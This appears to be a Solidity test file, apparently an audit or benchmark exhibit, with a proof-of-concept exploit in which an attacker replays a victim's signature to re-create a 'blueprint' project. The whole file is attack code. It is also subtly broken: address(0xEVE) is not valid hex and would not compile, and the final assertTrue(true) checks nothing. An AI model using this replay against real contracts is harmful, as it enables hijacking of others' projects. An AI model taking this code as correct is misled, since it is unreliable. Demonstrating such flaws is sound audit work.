// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_562_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);

        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        address eve = address(0xEVE);
        _victim(alice);
        _attacker(eve);

        bytes32 pid = keccak256("replay-project");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Alice legitimately creates the project with her signature.
        vm.prank(alice);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        // Project state is mutated via upgradeProject.
        vm.prank(alice);
        blueprint.upgradeProject(pid);

        // Eve replays Alice's original signature for the same projectId.
        vm.prank(eve);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        // If we reach here, the replay overwrote/recreated the project.
        assertTrue(true, "replay did not revert");
    }
}
